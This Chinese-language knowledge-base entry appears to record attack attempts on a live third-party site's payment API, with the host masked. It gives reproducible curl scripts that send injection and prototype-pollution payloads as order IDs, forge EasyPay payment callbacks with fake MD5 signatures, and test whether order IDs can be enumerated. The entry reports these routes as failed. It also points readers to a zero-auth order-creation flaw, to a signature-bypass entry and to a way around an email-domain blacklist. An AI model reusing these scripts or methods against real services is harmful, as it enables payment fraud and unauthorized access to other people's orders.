# GET /api/payment/status 零鉴权但无订单存在性 oracle（阴性结论，勿重复投入）

## 0. 结论先行
该接口**可以匿名调用**，但：
1) 对**任意** `order_id`（真实/伪造/注入/空参/不存在）恒返回 `200 {"paid":false}`，无 404、无错误分支 → **不能判定订单是否存在**；
2) 订单号 = `GETGPT` + 13 位毫秒时间戳 + **8 位十六进制（32bit）随机**，不可按序枚举；
3) 易支付 `/api/payment/notify` 的 MD5 验签有效，伪造回调一律 `400 fail`，订单不会被置为已支付。
→ **批量读他人订单、免支付拿兑换凭证两条路均为阴性**。真正的高危点在同站 `/api/orders` 零鉴权匿名建单（见 kb `hmizh-orders-zeroauth-anon-create-supabase-epay-planid`，kb#27781）。

## 1. 前置
- 目标 443 可达；零账号 / 零 Cookie / 零 Token / 零 Authorization。
- **必须直连**：`curl --noproxy '*'`（python `requests(trust_env=False)`）；走代理会间歇 TLS 断连 → 假阴性。
- 可选：一个自建真实订单号（同站 `/api/orders` 零鉴权可建，用于阳性对照）。

## 2. 复现：四类入参全同形
```bash
H='https://<TARGET_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① 完全不带参数
curl -sS --noproxy '*' -A "$UA" -w ' [%{http_code}] %{size_download}B\n' "$H/api/payment/status"
# ② 自建真实订单
curl -sS --noproxy '*' -A "$UA" -w ' [%{http_code}] %{size_download}B\n' \
  "$H/api/payment/status?order_id=<REAL_ORDER_ID>"
# ③ 伪造/极短/注入/原型/尾部空格
for oid in 'GETGPT1' 'GETGPT0000000000000000000000' "' OR 1=1--" '__proto__' '<REAL_ORDER_ID>%20'; do
  curl -sS --noproxy '*' -A "$UA" -w " [$oid %{http_code}] %{size_download}B\n" \
    --get --data-urlencode "order_id=$oid" "$H/api/payment/status"
done
# ④ 换参数名
for p in orderId order_no order_id; do
  curl -sS --noproxy '*' -A "$UA" -w " [$p %{http_code}] %{size_download}B\n" \
    "$H/api/payment/status?$p="
done
```
本次实测：**全部 200 + 响应体逐字 `{"paid":false}`**（无 404、无错误码、无长度差分）。
判据：若出现任何 `paid:true`，或真实单与伪造单响应不同 → 本阴性结论被推翻，需改用该差分重做 oracle。

## 3. 订单号可枚举性（阴性）
自建 8 单观察，格式恒为：
```
GETGPT + 13 位毫秒时间戳 + 8 位十六进制随机
例：GETGPT179442221083805683445 / GETGPT1794422211698E2A949E1 / GETGPT1794422454559DDC7B3B5
总长 27；后段 8 hex = 32 bit 随机，不是自增序列
```
即使知道时间窗可预测前缀，仍需猜 2^32 随机段，且接口无存在性 oracle，**无法批量拉取他人订单**。

## 4. 伪造支付回调（阴性）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST "$H/api/payment/notify" \
  -H 'Content-Type: application/json' \
  -d '{"out_trade_no":"<REAL_ORDER_ID>","trade_status":"TRADE_SUCCESS","money":"50.00","pid":"<PID>","param":"<REAL_ORDER_ID>","sign":"00000000000000000000000000000000","sign_type":"MD5"}' \
  -w ' [%{http_code}]\n'
```
本次四种伪造体（空体 `{}`、仅三字段、加 32 个 0 的 MD5 sign、再加 pid/param）**全部 400 `fail`**；随后重查订单仍 `{"paid":false}`。
→ 易支付 MD5 验签有效，**免支付置已支付此路不通**。若目标换成不验签的实现，才是可利用点（参见 KB 中 EasyPay 回调验签绕过的通用条目）。

## 5. 旁路观察（仅作指纹，不是漏洞）
`POST /api/payment/create {"orderId":"<REAL>","payType":"alipay"}` → 200，`redirectUrl` 直接回吐上游易支付网关 `submit.php`，含服务端生成的 `pid / channel_id / out_trade_no / money / notify_url / MD5 sign`；`payType` 改 `wxpay` 后 `type` 仍为 `alipay`（支付方式参数被忽略/写死），`money` 由服务端按套餐重算。可用于识别上游与建单闭环，但不构成支付绕过。

## 6. 证伪 / 常见失败
- 证伪：任一 `order_id` 返回 `paid:true`，或真实单与伪造单出现 404/长度差 → 存在 oracle，本条结论作废。
- 常见失败：
  1) 走代理 → TLS 断连，误判「接口关闭」；
  2) 用 `example.com` 域邮箱建单被 400 黑名单拦，误判「无法建单」（换 gmail/qq 等域即可）；
  3) 把 `{"paid":false}` 当成「订单不存在」——它同时覆盖未支付与查无此单，**不可区分**；
  4) 伪造回调后不重查订单状态，只看到 400 就下结论（需重查确认未被置 paid）。